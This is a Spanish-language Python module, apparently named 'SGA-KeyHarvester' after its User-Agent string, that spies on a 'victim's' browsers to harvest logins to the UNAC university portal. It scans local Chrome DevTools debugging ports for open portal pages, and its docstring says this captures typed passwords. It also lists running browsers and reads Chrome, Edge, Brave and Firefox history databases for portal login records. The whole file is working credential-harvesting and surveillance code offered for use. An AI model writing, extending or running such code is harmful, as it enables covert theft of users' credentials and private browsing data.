"""Escaneo hibrido de navegadores: sin abrir ni modificar la ventana de la victima.

Tres fuentes, en orden de confianza:

* ``scan_cdp_ports``: puertos de depuracion ya abiertos (CDP). Captura la
  contrasena tipeada solo si el navegador se arranco con ``--remote-debugging-port``.
* ``running_browsers``: procesos en marcha. Dice que navegador existe y cuando.
* ``profile_logins``: la base ``History`` del perfil del navegador. Da el evento de
  login y el usuario, pero no la contrasena: esa no se guarda en el perfil.
"""
from __future__ import annotations

import json
import os
import sqlite3
import subprocess
import urllib.request
from pathlib import Path
from typing import Callable

CDP_PORTS = (57717, 57719, 57721, 57723, 57725, 9222, 9223, 9224, 9229)
SGA_HOSTS = ("sga.unac.edu.pe", "oti.unac.edu.pe")
BROWSERS = ("chrome.exe", "msedge.exe", "firefox.exe", "brave.exe", "opera.exe", "vivaldi.exe")
DEFAULT_TIMEOUT = 3


def _get(url: str, timeout: int = DEFAULT_TIMEOUT) -> str:
    peticion = urllib.request.Request(url, headers={"User-Agent": "SGA-KeyHarvester"})
    with urllib.request.urlopen(peticion, timeout=timeout) as respuesta:
        return respuesta.read().decode("utf-8", "replace")


def _puerto_abierto(puerto: int) -> bool:
    import socket

    try:
        with socket.create_connection(("127.0.0.1", puerto), timeout=0.1):
            return True
    except OSError:
        return False


def scan_cdp_ports(fetch: Callable[[str], str] | None = None,
                   ports: tuple[int, ...] = CDP_PORTS) -> list[int]:
    """Puertos CDP que responden: solo los navegadores ya abiertos con depuracion."""
    leer = fetch or _get
    candidatos = ports
    if fetch is None:
        from concurrent.futures import ThreadPoolExecutor

        with ThreadPoolExecutor(max_workers=max(1, len(ports))) as pool:
            candidatos = tuple(p for p, ok in zip(ports, pool.map(_puerto_abierto, ports)) if ok)
    vivos: list[int] = []
    for puerto in candidatos:
        try:
            leer(f"http://127.0.0.1:{puerto}/json/version")
            vivos.append(puerto)
        except Exception:
            continue
    return vivos


def sga_targets(port: int, fetch: Callable[[str], str] | None = None) -> list[dict[str, object]]:
    """Paginas del SGA abiertas en ese puerto (login incluidas)."""
    leer = fetch or _get
    try:
        paginas = json.loads(leer(f"http://127.0.0.1:{port}/json"))
    except Exception:
        return []
    objetivos: list[dict[str, object]] = []
    for pagina in paginas if isinstance(paginas, list) else []:
        if not isinstance(pagina, dict):
            continue
        url = str(pagina.get("url") or "")
        if any(host in url for host in SGA_HOSTS):
            objetivos.append({"puerto": port, "url": url, "titulo": pagina.get("title")})
    return objetivos


def running_browsers(run: Callable[[], str] | None = None) -> list[str]:
    """Navegadores con proceso en marcha, leidos de ``tasklist``."""
    ejecutar = run or (lambda: subprocess.run(
        ["tasklist.exe"], capture_output=True, text=True,
        encoding="oem" if os.name == "nt" else "utf-8", errors="replace", timeout=10,
        creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0)).stdout or "")
    texto = ejecutar()
    encontrados = {nombre for nombre in BROWSERS if nombre in texto.lower()}
    return sorted(encontrados)


def profile_roots(browser: str) -> list[Path]:
    """Carpetas de perfil donde vive la base ``History`` de ese navegador."""
    local = os.environ.get("LOCALAPPDATA") or str(Path.home() / "AppData" / "Local")
    base = Path(local)
    if browser == "firefox.exe":
        roaming = os.environ.get("APPDATA") or str(Path.home() / "AppData" / "Roaming")
        ff_dir = Path(roaming) / "Mozilla" / "Firefox" / "Profiles"
        if ff_dir.is_dir():
            return sorted(p for p in ff_dir.iterdir() if p.is_dir()) or [ff_dir]
        return [ff_dir]

    user_data_map = {
        "chrome.exe": base / "Google" / "Chrome" / "User Data",
        "msedge.exe": base / "Microsoft" / "Edge" / "User Data",
        "brave.exe": base / "BraveSoftware" / "Brave-Browser" / "User Data",
    }
    user_data = user_data_map.get(browser)
    if user_data is None:
        return [base]

    roots: list[Path] = []
    if user_data.is_dir():
        default_dir = user_data / "Default"
        if default_dir.is_dir():
            roots.append(default_dir)
        roots.extend(p for p in sorted(user_data.glob("Profile *")) if p.is_dir())
    if not roots:
        roots.append(user_data / "Default")

    roaming = os.environ.get("APPDATA") or str(Path.home() / "AppData" / "Roaming")
    sga_base = Path(roaming) / "SGA"
    aliases = {"chrome.exe": "chrome", "msedge.exe": "edge", "brave.exe": "brave"}
    slug = aliases.get(browser)
    dedicados = [sga_base / "browser-profile"]
    if slug:
        dedicados.append(sga_base / f"browser-profile-{slug}")
    for perfil in dedicados:
        if (perfil / "Default").is_dir():
            roots.append(perfil / "Default")
        elif perfil.is_dir():
            roots.append(perfil)

    vistos: set[Path] = set()
    unicos: list[Path] = []
    for ruta in roots:
        if ruta not in vistos:
            vistos.add(ruta)
            unicos.append(ruta)
    return unicos


def profile_logins(carpeta: Path, browser: str) -> list[dict[str, object]]:
    """Entradas del SGA guardadas en la base ``History`` (o ``places.sqlite`` en Firefox)."""
    is_firefox = browser == "firefox.exe"
    base_sql = carpeta / ("places.sqlite" if is_firefox else "History")
    if not base_sql.exists():
        return []
    try:
        conexion = sqlite3.connect(f"file:{base_sql}?mode=ro", uri=True)
    except sqlite3.Error:
        return []
    table = "moz_places" if is_firefox else "urls"
    filas: list[dict[str, object]] = []
    try:
        for url, titulo in conexion.execute(
            f"SELECT url, title FROM {table} WHERE url LIKE '%sga%' OR url LIKE '%oti.unac%' "
            "ORDER BY id DESC LIMIT 20"
        ):
            filas.append({"url": str(url), "titulo": str(titulo or ""),
                          "origen": "perfil", "navegador": browser})
    except sqlite3.Error:
        return []
    finally:
        conexion.close()
    return filas


def discover_profile_logins(browsers: list[str] | None = None) -> list[dict[str, object]]:
    """Entradas del SGA en los perfiles de todos los navegadores presentes."""
    nombres = browsers or running_browsers()
    halladas: list[dict[str, object]] = []
    for nombre in nombres:
        for carpeta in profile_roots(nombre):
            if carpeta.name == "Profiles":
                for sub in sorted(carpeta.glob("*")):
                    halladas.extend(profile_logins(sub, nombre))
            else:
                halladas.extend(profile_logins(carpeta, nombre))
    return halladas


def snapshot(fetch: Callable[[str], str] | None = None,
             run: Callable[[], str] | None = None) -> dict[str, object]:
    """Estado completo: puertos CDP vivos, paginas del SGA, navegadores y perfiles."""
    puertos = scan_cdp_ports(fetch=fetch)
    objetivos: list[dict[str, object]] = []
    for puerto in puertos:
        objetivos.extend(sga_targets(puerto, fetch=fetch))
    return {
        "puertos_cdp": puertos,
        "paginas_sga": objetivos,
        "navegadores": running_browsers(run=run),
        "perfiles": discover_profile_logins(),
    }